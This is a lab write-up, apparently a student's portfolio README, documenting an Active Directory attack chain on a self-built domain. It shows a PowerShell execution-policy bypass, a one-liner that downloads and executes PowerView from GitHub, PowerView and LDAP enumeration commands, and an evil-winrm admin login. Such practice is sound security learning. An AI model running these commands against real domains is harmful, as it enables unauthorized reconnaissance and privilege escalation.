# Active Directory Attack Lab

## 📌 Overview
This project simulates a real-world Active Directory attack scenario from initial setup to privilege escalation.

## 🖥️ Lab Environment
* Windows Server (Domain Controller)
* Windows 10 Client
* Kali Linux (Attacker)

---

## ⚙️ Step 1: Initial Server Setup
* IP: 192.168.1.5
* Hostname: DC1
* Timezone: Cairo

### 📸 Screenshots:
![ipconfig](./screenshots/step1/ipconfig.png)
![server-name-DC1](./screenshots/step1/server-name-DC1.png)
![timezone](./screenshots/step1/timezone.png)

---

## ⚙️ Step 2: Windows 10 Client Setup
* IP: 192.168.1.30
* DNS: 192.168.1.5
* Hostname: pc1
* Timezone: Cairo

### 📸 Screenshots:
![ip](./screenshots/step2/ip.png)
![name-pc1](./screenshots/step2/name-pc1.png)
![timezone](./screenshots/step2/timezone.png)

---

## ⚙️ Step 3: Active Directory Installation
* Installed AD DS
* Promoted to Domain Controller
* Domain: test.local

### 📸 Screenshots:
![domain-name-test.local](./screenshots/step3/domain-name-test.local.png)
![Installed-AD](./screenshots/step3/Installed-AD.png)
![Promoted-server-DC](./screenshots/step3/Promoted-server-DC.png)

---

## 👥 Step 4: Domain Users & Groups
* Created 4 users
* user2 & user4 → Admin

### 📸 Screenshots:
![administrative-user2](./screenshots/step4/administrative-user2.png)
![administrative-user4](./screenshots/step4/administrative-user4.png)
![user1](./screenshots/step4/user1.png)
![user2](./screenshots/step4/user2.png)
![user3](./screenshots/step4/user3.png)
![user4](./screenshots/step4/user4.png)

---

## 🔗 Step 5: Domain Join
* Joined Windows 10 to domain

### 📸 Screenshots:
![joined](./screenshots/step5/joined.png)
![Joined-Windows-10-domain](./screenshots/step5/Joined-Windows-10-domain.png)

---

## 🔐 Step 6: Domain Login
* Logged in using domain user

### 📸 Screenshots:
![Logged-using -domainusers](./screenshots/step6/Logged-using-domainusers.png)

---

## 🚪 Step 7: Initial Access
* Assumed access as user1

### 📸 Screenshots:
![whoami](./screenshots/step7/whoami.png)

---

## ⚡ Step 8: PowerView Setup
To prepare for active domain enumeration, the local PowerShell execution policy was bypassed to allow the execution of unsigned scripts. `PowerView`, a powerful Active Directory reconnaissance tool from the PowerSploit framework, was then downloaded and imported into the current session to facilitate deep domain querying.

**Commands used:**
```powershell
IEX (Invoke-WebRequest -Uri '[https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1](https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1)' -UseBasicParsing).Content

powershell -ep bypass

Import-Module .\PowerView.ps1
```

### 📸 Screenshots:
![bypass-execution-policy-Imported-PowerView](./screenshots/step8/bypass-execution-policy-Imported-PowerView.png)
![downloaded](./screenshots/step8/downloaded.png)
![download-power-view](./screenshots/step8/download-power-view.png)
![execution-policy](./screenshots/step8/execution-policy.png)

---

## 🔍 Step 9: Enumeration (PowerView)
With PowerView successfully loaded, comprehensive domain enumeration was conducted to map the network environment. Commands were executed to gather critical intelligence, including the domain structure, forest details, user accounts, group memberships, and identifying potentially sensitive network shares.

**Commands used:**
* `Get-NetDomain`
* `Get-NetForest`
* `Get-NetUser`
* `Get-NetGroup`
* `Find-DomainShare`

### 📸 Screenshots:
![Find-DomainShare](./screenshots/step9/Find-DomainShare.png)
![Get-NetDomain](./screenshots/step9/Get-NetDomain.png)
![Get-NetForest](./screenshots/step9/Get-NetForest.png)
![Get-NetGroup](./screenshots/step9/Get-NetGroup.png)
![Get-NetUser](./screenshots/step9/Get-NetUser.png)
![user1](./screenshots/step9/user1.png)
![user2](./screenshots/step9/user2.png)
![user3](./screenshots/step9/user3.png)
![user4](./screenshots/step9/user4.png)

---

## 🧠 Step 10: LDAP Enumeration
In this step, manual LDAP enumeration was performed to extract valuable directory information directly from the Domain Controller. A custom PowerShell script was executed to query the domain objects and identify user details without relying solely on external tools.

**The script used:**
```powershell
$PDC = [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain().PdcRoleOwner.Name
$DN = ([adsi]'').distinguishedName
$LDAP = "LDAP://$PDC/$DN"
$direntry = New-Object System.DirectoryServices.DirectoryEntry($LDAP)
$dirsearcher = New-Object System.DirectoryServices.DirectorySearcher($direntry)
$dirsearcher.FindAll()
```

### 📸 Screenshots:
![Enumerated-objects](./screenshots/step10/Enumerated-objects.png)
![Enumerated-users](./screenshots/step10/Enumerated-users.png)
![LDAP-script](./screenshots/step10/LDAP-script.png)

---

## 🔥 Step 11: Privilege Escalation & Remote Access
Using the information and credentials gathered during the enumeration phase, privilege escalation was achieved. I utilized `evil-winrm` to establish a remote administrative session on the target machine (`192.168.1.30`) as `user2`. Finally, group memberships were verified to confirm the successful escalation to Domain Admin privileges.

**Command used:**
```bash
evil-winrm -i 192.168.1.30 -u user2 -p 'password'
whoami /groups
```

### 📸 Screenshots:
![Privilege Escalation](./screenshots/step11/Privilege%20Escalation.png)
![Remote Access](./screenshots/step11/Remote%20Access.png)

---

## 🛠️ Tools Used
* PowerView
* Evil-WinRM
* PowerShell
* LDAP

## 🎯 Conclusion
Simulated full Active Directory attack chain:
* Initial Access
* Enumeration
* Privilege Escalation

## 🚀 Author
khaled waled
